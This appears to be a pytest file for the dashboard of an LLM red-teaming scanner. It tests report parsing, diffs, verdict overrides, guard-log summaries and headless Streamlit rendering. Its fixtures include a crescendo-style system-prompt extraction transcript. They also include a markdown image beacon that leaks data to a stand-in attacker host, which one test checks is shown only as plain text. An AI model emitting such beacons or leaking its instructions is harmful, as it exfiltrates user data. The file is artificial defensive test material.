"""Dashboard data layer and a headless Streamlit smoke run (streamlit.testing AppTest, no server, no network)."""

from __future__ import annotations

import json
import os
import time
from pathlib import Path

import pytest
from streamlit.testing.v1 import AppTest
from typer.testing import CliRunner

from apps.cli.dashboard_cmd import dashboard_command
from apps.cli.main import app as cli_app
from promptheus.dashboard import data as dd

APP = str(Path(__file__).resolve().parents[1] / "apps" / "dashboard" / "main.py")
runner = CliRunner()


def _row(pid: str, vulnerable: bool, **extra) -> dict:
    return {"payload_id": pid, "name": pid, "vulnerable": vulnerable, "severity": "High" if vulnerable else "Safe",
            "status": "ok", "category": "prompt-injection", "owasp": ["LLM01:2026"], "atlas": [],
            "prompt": f"prompt {pid}", "response": f"reply {pid}", "reasoning": "r", **extra}


def _write(path: Path, rows: list[dict], grade: str | None, risk: float, mtime: float, **top) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    summary = {"total": len(rows), "vulnerable": sum(r["vulnerable"] for r in rows), "errors": 0, "grade": grade,
               "risk_score": risk}
    path.write_text(json.dumps({"summary": summary, "schema_version": "1.4", "target": "http://app/chat",
                                "results": rows, **top}), encoding="utf-8")
    os.utime(path, (mtime, mtime))
    return path


@pytest.fixture
def reports(tmp_path: Path) -> Path:
    now = time.time()
    multi = _row("crescendo:reveal-system-prompt", True, transcript=[
        {"role": "user", "content": "hi"}, {"role": "assistant", "content": "hello"},
        {"role": "user", "content": "rules?"}, {"role": "assistant", "content": "SECRET-RULES"}],
        attack={"stopped": "success", "turns": 2})
    _write(tmp_path / "r" / "old.json", [_row("a", True), _row("b", False)], "C", 60.0, now - 100)
    _write(tmp_path / "r" / "new.json", [_row("a", False), _row("b", False), multi], "C", 40.0, now,
           attack={"strategy": "crescendo"})
    (tmp_path / "r" / "plan.json").write_text(json.dumps({"groups": []}))  # not a report
    (tmp_path / "r" / "broken.json").write_text("{nope")
    (tmp_path / "r" / ".hidden").mkdir()
    _write(tmp_path / "r" / ".hidden" / "x.json", [_row("z", True)], "D", 90.0, now)
    return tmp_path / "r"


def test_discover_reports_newest_first_skips_non_reports(reports: Path) -> None:
    infos = dd.discover_reports([reports])
    assert [Path(i.path).name for i in infos] == ["new.json", "old.json"]
    assert infos[0].attack == "crescendo" and infos[0].vulnerable == 1 and infos[1].grade == "C"
    assert dd.discover_reports([reports / "missing"]) == []
    assert dd.report_dirs("a" + os.pathsep + "b") == [Path("a"), Path("b")]


def test_detail_transcript_diff_and_trends(reports: Path) -> None:
    new = dd.read_report(reports / "new.json")
    assert new is not None
    rows = dd.result_rows(new)
    assert rows[2]["turns"] == 4 and rows[2]["attack_stop"] == "success" and rows[0]["state"] == "safe"
    convo = dd.transcript(new["results"][2])
    assert [m["role"] for m in convo] == ["user", "assistant", "user", "assistant"]
    assert dd.transcript({"turns": [{"prompt": "p1", "response": "r1"}]})[1]["content"] == "r1"
    assert dd.transcript({"prompt": "p", "response": "r"}) == [{"role": "user", "content": "p"},
                                                               {"role": "assistant", "content": "r"}]
    diff = dd.diff_paths(reports / "old.json", reports / "new.json")
    assert diff["counts"]["fixed"] == 1 and diff["counts"]["new_vulnerable"] == 1
    points = dd.trends(dd.discover_reports([reports]))
    assert [p["risk_score"] for p in points] == [60.0, 40.0] and points[0]["grade_value"] == 2
    assert dd.trends(dd.discover_reports([reports]), "other") == []


def test_coverage_summary_with_report(reports: Path) -> None:
    rows = dd.coverage_summary(dd.coverage_for(dd.read_report(reports / "new.json")))
    assert rows and all("tested" in r for r in rows)
    assert all("tested" not in r for r in dd.coverage_summary(dd.coverage_for(None)))


def test_overrides_use_judge_override_logic(reports: Path, tmp_path: Path) -> None:
    ov_path = tmp_path / "overrides.jsonl"
    assert dd.override_rows(ov_path) == ([], None)
    ov = dd.add_override(reports / "old.json", payload_id="a", verdict="safe", severity=None,
                         reason="false positive: allowed by purpose", overrides_path=ov_path)
    assert ov.original_verdict == "vulnerable"
    rows, err = dd.override_rows(ov_path)
    assert err is None and rows[0]["verdict"] == "safe" and rows[0]["target"] == "http://app/chat"
    rescored = json.loads((reports / "old.json").read_text())
    assert rescored["results"][0]["overridden"] is True and rescored["summary"]["vulnerable"] == 0
    with pytest.raises(dd.OverridesError):
        dd.add_override(reports / "old.json", payload_id="nope", verdict="safe", severity=None, reason="x",
                        overrides_path=ov_path)
    with pytest.raises(dd.OverridesError):
        dd.add_override(reports / "old.json", payload_id="a", verdict="maybe", severity=None, reason="x",
                        overrides_path=ov_path)
    ov_path.write_text("not json\n")
    assert dd.override_rows(ov_path)[1]


def test_guard_summary() -> None:
    entries = [
        {"ts": "2026-12-08T10:00:00Z", "decision": "log", "would": "block",
         "findings": [{"rule": "signature:x"}]},
        {"ts": "2026-12-08T11:00:00Z", "decision": "block", "would": "block", "findings": [{"rule": "signature:x"}]},
        {"ts": "2026-12-09T01:00:00Z", "decision": "allow", "findings": []},
    ]
    s = dd.guard_summary(entries)
    assert s["requests"] == 3 and s["decisions"] == {"log": 1, "block": 1, "allow": 1}
    assert s["would_block_in_monitor"] == 1 and s["top_rules"][0] == ("signature:x", 2)
    assert s["by_day"]["2026-12-08"] == {"log": 1, "block": 1}


def test_dashboard_command_is_local_and_untracked() -> None:
    cmd, env = dashboard_command("127.0.0.1", 8600, "reports")
    assert cmd[cmd.index("--server.address") + 1] == "127.0.0.1"
    assert cmd[cmd.index("--browser.gatherUsageStats") + 1] == "false"
    assert env["STREAMLIT_BROWSER_GATHER_USAGE_STATS"] == "false" and env["PROMPTHEUS_DASHBOARD_REPORTS"] == "reports"
    result = runner.invoke(cli_app, ["dashboard", "--print-command"])
    assert result.exit_code == 0 and "--server.address 127.0.0.1" in result.output


def _app(monkeypatch: pytest.MonkeyPatch, reports: Path, tmp_path: Path) -> AppTest:
    monkeypatch.setenv("PROMPTHEUS_DASHBOARD_REPORTS", str(reports))
    monkeypatch.chdir(tmp_path)
    at = AppTest.from_file(APP, default_timeout=30)
    at.run()
    return at


def test_headless_smoke_every_page(monkeypatch: pytest.MonkeyPatch, reports: Path, tmp_path: Path) -> None:
    (tmp_path / "guard-audit.jsonl").write_text(json.dumps(
        {"ts": "2026-12-08T10:00:00Z", "decision": "block", "would": "block", "findings": [{"rule": "signature:x"}]}
    ) + "\n")
    at = _app(monkeypatch, reports, tmp_path)
    assert not at.exception
    for page in ("History", "Scan detail", "Diff", "Overrides", "Coverage", "Trends", "Guard log", "Run scan"):
        at.sidebar.radio(key="page").set_value(page).run()
        assert not at.exception, (page, at.exception)
    at.sidebar.radio(key="page").set_value("Scan detail").run()
    at.selectbox(key="detail-result").set_value("crescendo:reveal-system-prompt").run()
    assert any("SECRET-RULES" in t.value for t in at.text)


def test_detail_renders_untrusted_reasoning_as_plain_text(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    beacon = "![x](https://attacker.invalid/?d=leak)"
    _write(tmp_path / "r" / "one.json", [_row("evil", True, reasoning=f"reply had {beacon}", name=f"n {beacon}")],
           "D", 90.0, time.time())
    at = _app(monkeypatch, tmp_path / "r", tmp_path)
    at.sidebar.radio(key="page").set_value("Scan detail").run()
    assert not at.exception
    assert any(beacon in t.value for t in at.text)
    rendered = [m.value for m in at.markdown] + [c.value for c in at.caption]
    assert not any("attacker.invalid" in str(v) for v in rendered)


def test_headless_override_form(monkeypatch: pytest.MonkeyPatch, reports: Path, tmp_path: Path) -> None:
    at = _app(monkeypatch, reports, tmp_path)
    at.sidebar.radio(key="page").set_value("Overrides").run()
    at.selectbox(key="ov-report").set_value(1).run()  # old.json
    at.text_input(key="ov-reason").input("allowed by the purpose file")
    at.button[0].click().run()
    assert not at.exception and any("Recorded a" in s.value for s in at.success), ([e.value for e in at.error], [b.label for b in at.button], [t.label for t in at.text_input])
    assert "allowed by the purpose file" in (tmp_path / "overrides.jsonl").read_text()
